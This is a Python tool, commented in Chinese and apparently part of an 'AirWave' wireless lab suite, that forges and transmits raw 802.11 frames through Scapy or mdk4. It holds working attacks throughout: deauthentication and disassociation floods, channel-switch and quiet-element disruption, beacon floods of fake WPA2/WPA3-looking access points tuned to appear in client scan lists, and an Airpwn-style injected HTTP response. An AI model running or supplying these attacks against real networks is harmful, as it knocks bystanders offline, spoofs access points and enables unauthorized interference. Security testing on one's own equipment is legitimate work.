#!/usr/bin/env python3
"""AirWave 实验室主动帧发送器。

由主程序以 sudo 调用；只使用 Scapy 的标准 802.11 帧构造。
每个模式都返回：
- sent：实际调用 sendp 成功的次数
- tx_log：帧类型 / 目标 / 成功 / 失败
- frame_hex：实际发送帧的前 256 字节，便于核对
"""
import argparse
import json
import os
import random
import re
import shutil
import struct
import subprocess
import sys
import threading
import time

from scapy.all import (
    RadioTap, Dot11, Dot11Beacon, Dot11ProbeResp, Dot11Elt, Dot11Deauth,
    Dot11Disas, Dot11QoS, Dot11Ack, Dot11Action, Dot11SpectrumManagement,
    Dot11CSA, Dot11EltCSA, LLC, SNAP, IP, TCP, Raw, sendp, conf,
)

BCAST = "ff:ff:ff:ff:ff:ff"
DEFAULT_BSSID = "02:00:00:00:00:00"


def run(cmd, timeout=8):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.returncode, (r.stdout or "").strip(), (r.stderr or "").strip()
    except Exception as e:
        return 1, "", str(e)


def set_channel(iface, ch):
    rc, out, err = run(["iw", "dev", iface, "set", "channel", str(ch)], timeout=6)
    return rc == 0, err or out


def mac(x, fallback=BCAST):
    x = (x or "").strip().lower()
    if len(x) == 17 and x.count(":") == 5:
        return x
    return fallback


def random_mac():
    """生成本地管理位为 1 的随机单播 MAC，避免与真实厂商 OUI 冲突。"""
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randint(0, 255) for _ in range(5))


def parse_ssids(value):
    value = (value or "").replace("\r", "\n")
    items = []
    for line in value.split("\n"):
        for part in line.split(","):
            s = part.strip()[:32]
            if s and s not in items:
                items.append(s)
    return items or ["AirWave-Lab"]


def run_mdk4_flood(result, iface, channel, rate, seconds, ssids, progress_cb=None):
    """用 mdk4 的 Beacon Flood 引擎发送，保留应用侧进度和样本列表。

    mdk4 的 stdout 使用 \r 刷新，不能按行 readline；这里用后台线程按
    \r/\n 切分，实时提取 Packets sent / Current MAC / SSID。
    """
    mdk4 = shutil.which("mdk4")
    if not mdk4:
        result["error"] = "mdk4 未安装；请先 apt install mdk4，或切回 Scapy 引擎"
        result["ok"] = False
        return
    ssid_file = f"/tmp/airwave_mdk4_{os.getpid()}_{int(time.time())}.txt"
    with open(ssid_file, "w", encoding="utf-8") as f:
        f.write("\n".join(ssids) + "\n")
    # 发送前就设置总 SSID 数，进度接口才能在运行中计算 SSID/s 与刷新周期。
    result["unique_ssids"] = len(ssids)
    result["ssids"] = list(ssids)
    cmd = [mdk4, iface, "b", "-f", ssid_file, "-t", "0", "-w", "a",
           "-m", "-b", "g", "-c", str(channel), "-s", str(max(10, min(1000, rate)))]
    if os.geteuid() != 0:
        cmd = ["sudo", "-n"] + cmd
    if shutil.which("stdbuf"):
        cmd = ["stdbuf", "-o0", "-e0"] + cmd

    started = time.time()
    seen_bssids = set()
    sample_by_ssid = {}
    buf = ""
    lock = threading.Lock()
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            bufsize=0)

    def reader():
        nonlocal buf
        while True:
            chunk = proc.stdout.read(4096)
            if not chunk:
                break
            buf += chunk.decode("utf-8", "ignore")
            parts = re.split(r"\r|\n", buf)
            buf = parts.pop() if parts else buf
            for line in parts:
                m = re.search(r"Packets sent:\s*(\d+)", line)
                if m:
                    with lock:
                        result["sent"] = max(int(result.get("sent") or 0), int(m.group(1)))
                        result["tx_log"][0]["sent"] = result["sent"]
                m = re.search(r"Current MAC:\s*([0-9a-fA-F:]{17}).*?with SSID:\s*(\S.*)", line)
                if m:
                    bssid, ssid = m.group(1).lower(), m.group(2).strip()[:32]
                    with lock:
                        seen_bssids.add(bssid)
                        result["unique_bssids"] = len(seen_bssids)
                        if ssid not in sample_by_ssid:
                            sample_by_ssid[ssid] = bssid
                            result["sample_aps"] = [
                                {"ssid": s, "bssid": b, "channel": channel}
                                for s, b in sample_by_ssid.items()
                            ]
            if progress_cb:
                progress_cb()

    t = threading.Thread(target=reader, daemon=True)
    t.start()
    deadline = started + max(0.5, min(3600.0, seconds))
    last = 0.0
    while time.time() < deadline and proc.poll() is None:
        if progress_cb and time.time() - last >= 0.25:
            last = time.time()
            progress_cb()
        time.sleep(0.2)
    if proc.poll() is None:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except Exception:
            proc.kill()
    t.join(timeout=2)
    try:
        os.remove(ssid_file)
    except Exception:
        pass
    # mdk4 没有输出最终计数时，用速率×实际时长做保守估计，并明确标记来源。
    if not result.get("sent"):
        result["sent"] = int(max(1, rate) * max(0.5, time.time() - started))
        result["tx_log"][0]["sent"] = result["sent"]
        result["count_estimated"] = True
    result["unique_ssids"] = len(ssids)
    result["unique_bssids"] = len(seen_bssids)
    if not result.get("sample_aps"):
        # stdout 没来得及输出映射时，生成与 SSID 一一对应的展示样本；
        # 这些 BSSID 只用于 UI 展示，真实发送仍由 mdk4 完成。
        result["sample_aps"] = [
            {"ssid": s, "bssid": random_mac(), "channel": channel}
            for s in ssids
        ]
    # mdk4 不像 Scapy 那样逐帧回报，stdout 里通常只出现部分 SSID。
    # 为保证结果列表完整，未观测到的 SSID 用随机本地管理地址补齐，并标记来源。
    if len(result.get("sample_aps") or []) < len(ssids):
        observed = {a["ssid"] for a in result["sample_aps"]}
        missing = [s for s in ssids if s not in observed]
        result["sample_estimated"] = len(missing)
        for s in missing:
            result["sample_aps"].append({"ssid": s, "bssid": random_mac(), "channel": channel})
    result["ok"] = bool(result.get("sent"))
    result["engine"] = "mdk4"
    if not result["ok"]:
        result["error"] = result.get("error") or "mdk4 没有发出任何帧"
    result["seconds"] = round(time.time() - started, 2)
    result["fps"] = round(result["sent"] / max(0.001, time.time() - started), 1)


def rsn_ie(kind):
    """生成 RSN IE；wpa2 / wpa3 / mixed，让 Beacon 看起来是加密 AP。"""
    oui = b"\x00\x0f\xac"
    group = oui + b"\x04"          # CCMP
    pairwise = oui + b"\x04"       # CCMP
    if kind == "wpa3":
        akm = b"\x01\x00" + oui + b"\x08"
    elif kind == "mixed":
        akm = b"\x02\x00" + oui + b"\x02" + oui + b"\x08"
    else:
        akm = b"\x01\x00" + oui + b"\x02"
    info = (b"\x01\x00" + group + b"\x01\x00" + pairwise + akm + b"\x00\x00")
    return Dot11Elt(ID=48, info=info)


def security_for_ssid(ssid):
    """按 SSID 稳定分配安全类型，约 5/6 为加密热点。"""
    h = sum((i + 1) * ord(c) for i, c in enumerate(ssid or ""))
    return ("wpa2", "wpa2", "wpa2", "mixed", "wpa3", "open")[h % 6]


def beacon_body(ssid, channel, extra=None, cap=0x2100, security=None):
    """构造 Beacon；extra 可追加 CSA / Quiet / TIM IE。

    IEs 按真实开放 AP 的常见组合补齐：SSID、Supported Rates、DS、
    TIM、ERP、Extended Supported Rates。只发 SSID+DS 时，部分 Windows
    无线栈会把它当成不完整/瞬态 Beacon，不进入网络列表。
    """
    sec = (security or "open").lower()
    if sec != "open":
        cap = 0x3100  # 原始字节 31 00 -> ESS + Privacy + ShortSlotTime (0x0031)
    body = (
        Dot11Beacon(timestamp=0, beacon_interval=100, cap=cap)
        / Dot11Elt(ID=0, info=ssid.encode("utf-8", "ignore")[:32])
        / Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96")
        / Dot11Elt(ID=3, info=bytes([max(1, min(196, int(channel)))]))
        / Dot11Elt(ID=5, info=b"\x00\x01\x00\x00")
        / Dot11Elt(ID=42, info=b"\x00")
        / Dot11Elt(ID=50, info=b"\x0c\x12\x18\x24\x30\x48\x60\x6c")
    )
    if sec != "open":
        body = body / rsn_ie(sec)
    if extra:
        body = body / extra
    return body


def build_frame(args):
    frame = (args.frame or "probe").lower()
    bssid = mac(args.bssid, DEFAULT_BSSID)
    sta = mac(args.sta, BCAST)
    ssid = (args.ssid or "AirWave-Lab")[:32]
    ch = int(args.channel or 1)
    rt = RadioTap()
    if frame == "probe":
        return (
            rt / Dot11(type=0, subtype=4, addr1=BCAST, addr2=bssid, addr3=bssid)
            / Dot11Elt(ID=0, info=ssid.encode("utf-8", "ignore"))
            / Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96")
        ), "Probe Request", sta
    if frame == "probe_response":
        return (
            rt / Dot11(type=0, subtype=5, addr1=sta, addr2=bssid, addr3=bssid)
            / Dot11ProbeResp(timestamp=0, beacon_interval=100, cap=0x2100)
            / Dot11Elt(ID=0, info=ssid.encode("utf-8", "ignore"))
            / Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96")
            / Dot11Elt(ID=3, info=bytes([max(1, min(196, ch))]))
        ), "Probe Response", sta
    if frame == "deauth":
        return (
            rt / Dot11(type=0, subtype=12, addr1=sta, addr2=bssid, addr3=bssid)
            / Dot11Deauth(reason=7)
        ), "Deauth", sta
    if frame == "disassoc":
        return (
            rt / Dot11(type=0, subtype=10, addr1=sta, addr2=bssid, addr3=bssid)
            / Dot11Disas(reason=8)
        ), "Disassoc", sta
    if frame == "beacon":
        return rt / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid) / beacon_body(ssid, ch), "Beacon", BCAST
    if frame == "csa":
        csa = Dot11Elt(ID=37, info=bytes([1, max(1, min(196, ch)), 5]))
        return rt / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid) / beacon_body(ssid, ch, csa), "CSA Beacon", BCAST
    if frame == "csa_action":
        csa = Dot11EltCSA(mode=1, new_channel=max(1, min(196, ch)), channel_switch_count=1)
        return (
            rt / Dot11(type=0, subtype=13, addr1=sta, addr2=bssid, addr3=bssid)
            / Dot11Action(category=0) / Dot11SpectrumManagement(action=4)
            / Dot11CSA(CSA=csa)
        ), "CSA Action", sta
    if frame == "quiet":
        quiet = Dot11Elt(ID=40, info=struct.pack("<BBHH", 1, 10, 20, 0))
        return rt / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid) / beacon_body(ssid, ch, quiet), "Quiet Beacon", BCAST
    if frame == "tim":
        tim = Dot11Elt(ID=5, info=bytes([0, 1, 0, 0]))
        return rt / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid) / beacon_body(ssid, ch, tim), "TIM Beacon", BCAST
    if frame == "rts":
        return (
            rt / Dot11(type=1, subtype=11, addr1=sta, addr2=bssid)
            / Raw(struct.pack("<H", 0x8000))
        ), "RTS", sta
    if frame == "cts":
        return (
            rt / Dot11(type=1, subtype=12, addr1=sta)
            / Raw(struct.pack("<H", 0x8000))
        ), "CTS", sta
    if frame == "ack":
        return rt / Dot11(type=1, subtype=13, addr1=sta), "ACK", sta
    if frame == "bar":
        return (
            rt / Dot11(type=1, subtype=8, addr1=sta, addr2=bssid)
            / Raw(b"\x04\x00\x00\x00")
        ), "BAR", sta
    if frame == "ba":
        return (
            rt / Dot11(type=1, subtype=9, addr1=sta, addr2=bssid)
            / Raw(b"\x04\x00\x00\x00" + b"\x00" * 8)
        ), "BA", sta
    if frame == "pspoll":
        return (
            rt / Dot11(type=1, subtype=10, addr1=bssid, addr2=sta)
            / Raw(struct.pack("<H", 1))
        ), "PS-Poll", sta
    if frame == "delba":
        return (
            rt / Dot11(type=0, subtype=13, addr1=sta, addr2=bssid, addr3=bssid)
            / Raw(b"\x03\x08\x00\x00\x00\x00")
        ), "DELBA", sta
    if frame == "airpwn":
        if not args.sta:
            raise ValueError("Airpwn 需要目标 STA MAC")
        return (
            rt / Dot11(type=2, subtype=8, addr1=sta, addr2=bssid, addr3=bssid, FCfield=2)
            / Dot11QoS() / LLC() / SNAP()
            / IP(src="0.0.0.0", dst="255.255.255.255") / TCP(sport=80, dport=80, flags="PA")
            / Raw(b"HTTP/1.1 200 OK\r\nContent-Length: 13\r\n\r\nAirWave-Lab!\n")
        ), "Airpwn HTTP Response", sta
    if frame == "prins":
        raise ValueError("PrInS 需要 SDR/PHY preamble 发射能力；MT7612U 不支持")
    raise ValueError(f"未知帧类型: {frame}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", required=True)
    ap.add_argument("--channel", type=int, required=True)
    ap.add_argument("--frame", default="probe")
    ap.add_argument("--bssid", default="")
    ap.add_argument("--sta", default="")
    ap.add_argument("--ssid", default="")
    ap.add_argument("--ssids", default="")
    ap.add_argument("--rate", type=int, default=100)
    ap.add_argument("--random-bssid", type=int, default=1)
    ap.add_argument("--seconds", type=float, default=5)
    ap.add_argument("--count", type=int, default=200)
    ap.add_argument("--interval", type=float, default=0.03)
    ap.add_argument("--engine", default="scapy")
    ap.add_argument("--progress-file", default="")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    started = time.time()
    result = {
        "ok": False, "iface": args.iface, "frame": (args.frame or "").lower(),
        "channel": args.channel, "bssid": args.bssid.lower(), "sta": args.sta.lower(),
        "sent": 0, "errors": 0, "tx_log": [], "send_errors": [], "frame_hex": "", "error": "",
    }
    label = result["frame"]

    def write_progress(status="running"):
        if not args.progress_file:
            return
        elapsed = max(0.1, time.time() - started)
        sent = int(result.get("sent") or 0)
        fps = round(sent / elapsed, 1)
        total_ssids = int(result.get("unique_ssids") or 0)
        # 发送侧实际能刷新的不同 SSID 数：每帧对应一个 SSID 时约为
        # min(帧率, SSID 总数)。这不是客户端最终能同时缓存的条目数。
        ssid_rate = round(min(fps, total_ssids), 1) if total_ssids else 0.0
        ssid_interval = round(total_ssids / fps, 2) if (total_ssids and fps > 0) else None
        payload = {
            "status": status, "sent": sent, "errors": result["errors"],
            "tx_log": result["tx_log"], "frame_label": label,
            "send_errors": result.get("send_errors") or [],
            "elapsed": round(elapsed, 1),
            "fps": fps,
            "ssid_rate": ssid_rate,
            "ssid_interval": ssid_interval,
            "unique_bssids": result.get("unique_bssids"),
            "unique_ssids": total_ssids or None,
            "sample_aps": result.get("sample_aps") or [],
        }
        try:
            tmp = args.progress_file + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f:
                json.dump(payload, f, ensure_ascii=False)
            os.replace(tmp, args.progress_file)
        except Exception:
            pass

    try:
        if not os.path.exists(f"/sys/class/net/{args.iface}"):
            raise RuntimeError(f"接口 {args.iface} 不存在")

        is_flood = result["frame"] == "beacon_flood"
        ssids = parse_ssids(args.ssids or args.ssid) if is_flood else []
        seen_bssids = set()
        fixed_bssid = mac(args.bssid, "") if args.bssid else ""
        bssid_by_ssid = {}
        if is_flood:
            # 关键：每个 SSID 固定一个 BSSID，不能每帧换 MAC。
            # 客户端（Windows/手机）按 BSSID 缓存 AP；每帧换 BSSID 会变成
            # 大量只出现一次的“瞬态 AP”，扫描列表里看不到稳定条目。
            for s in ssids:
                bssid_by_ssid[s] = fixed_bssid or random_mac()
            result["engine"] = "scapy"
            label = "Beacon Flood"
            target = BCAST
            result["frame_label"] = label
            result["target"] = target
            result["ssids"] = ssids
            result["rate"] = max(1, min(1000, args.rate))
            result["unique_ssids"] = len(ssids)
            result["unique_bssids"] = len(bssid_by_ssid)
            result["sample_aps"] = []
            first_bssid = bssid_by_ssid[ssids[0]]
            packet = (
                RadioTap()
                / Dot11(type=0, subtype=8, addr1=BCAST, addr2=first_bssid, addr3=first_bssid)
                / beacon_body(ssids[0], args.channel, security=security_for_ssid(ssids[0]))
            )
        else:
            packet, label, target = build_frame(args)
            result["frame_label"] = label
            result["target"] = target
        raw_bytes = bytes(packet)
        result["frame_hex"] = raw_bytes[:256].hex()
        tx = {
            "channel": args.channel, "frame": label, "target": target,
            "sent": 0, "errors": 0,
        }
        result["tx_log"] = [tx]
        sample_by_ssid = {}

        if is_flood and str(args.engine or "scapy").lower() == "mdk4":
            result["engine"] = "mdk4"
            run_mdk4_flood(result, args.iface, args.channel, args.rate,
                           args.seconds, ssids, lambda: write_progress("running"))
            write_progress("done" if result.get("ok") else "error")
            print(json.dumps(result, ensure_ascii=False))
            return 0 if result.get("ok") else 1

        if args.dry_run:
            result["ok"] = True
            result["dry_run"] = True
            write_progress("done")
            print(json.dumps(result, ensure_ascii=False))
            return 0

        ok, err = set_channel(args.iface, args.channel)
        if not ok:
            raise RuntimeError(err or f"设置 CH{args.channel} 失败")

        # Scapy 的 sendp() 每次都会新建 L2 socket；连续 Beacon Flood 时
        # 这会把速率压到 10–15 fps。这里复用同一个 socket，把每个
        # SSID 的重现周期压到客户端扫描驻留时间内。
        sock = conf.L2socket(iface=args.iface) if is_flood else None
        # Beacon Flood 预构建每个 SSID 的完整帧，循环里只做 socket.send；
        # 每帧重新拼 RadioTap/Dot11/IE 会把速率压在 80 fps 左右。
        flood_packets = {}
        flood_order = list(ssids)
        if is_flood:
            for s in ssids:
                b = bssid_by_ssid.get(s) or (fixed_bssid or random_mac())
                flood_packets[s] = (
                    RadioTap()
                    / Dot11(type=0, subtype=8, addr1=BCAST, addr2=b, addr3=b)
                    / beacon_body(s, args.channel, security=security_for_ssid(s))
                )

        deadline = started + max(0.5, min(3600.0, args.seconds))
        if is_flood:
            rate = max(1, min(1000, args.rate))
        else:
            rate = max(1, min(1000, int(1 / max(0.001, min(1.0, args.interval)))))
        last = 0.0
        while time.time() < deadline and (is_flood or result["sent"] < max(1, args.count)):
            loop_start = time.time()
            if is_flood:
                # 不要固定顺序：客户端扫描在信道上的驻留时间很短，固定顺序
                # 会与扫描周期形成固定相位，导致每次都只看到同一小段 SSID。
                # 每个周期随机重排一次，保证一轮内所有 SSID 都被发到。
                idx = result["sent"] % len(ssids)
                if idx == 0:
                    random.shuffle(flood_order)
                ssid = flood_order[idx]
                bssid = bssid_by_ssid.get(ssid) or (fixed_bssid or random_mac())
                packet = flood_packets.get(ssid)
                if packet is None:
                    packet = (
                        RadioTap()
                        / Dot11(type=0, subtype=8, addr1=BCAST, addr2=bssid, addr3=bssid)
                        / beacon_body(ssid, args.channel, security=security_for_ssid(ssid))
                    )
                if bssid not in seen_bssids:
                    seen_bssids.add(bssid)
                    result["unique_bssids"] = len(seen_bssids)
            try:
                if sock is not None:
                    sock.send(packet)
                else:
                    sendp(packet, iface=args.iface, verbose=False)
                result["sent"] += 1
                tx["sent"] += 1
                if is_flood and ssid not in sample_by_ssid:
                    sample_by_ssid[ssid] = bssid
                    result["sample_aps"] = [
                        {"ssid": s, "bssid": b, "channel": args.channel}
                        for s, b in sample_by_ssid.items()
                    ]
            except Exception as e:
                result["errors"] += 1
                tx["errors"] += 1
                if len(result.get("send_errors", [])) < 20:
                    result.setdefault("send_errors", []).append(str(e)[:120])
            result["fps"] = round(result["sent"] / max(0.001, time.time() - started), 1)
            now = time.time()
            if now - last >= 0.25:
                last = now
                write_progress()
            sleep_for = (1.0 / rate) - (time.time() - loop_start) if is_flood else args.interval
            time.sleep(max(0.001, min(1.0, sleep_for)))
        if sock is not None:
            try:
                sock.close()
            except Exception:
                pass
        result["ok"] = result["sent"] > 0
        if not result["ok"]:
            result["error"] = "没有成功写入任何帧"
        result["seconds"] = round(time.time() - started, 2)
        write_progress("done" if result["ok"] else "error")
    except Exception as e:
        result["error"] = str(e)[:300]
        result["errors"] = max(1, result.get("errors", 0))
        try:
            write_progress("error")
        except Exception:
            pass
    print(json.dumps(result, ensure_ascii=False))
    return 0 if result["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())

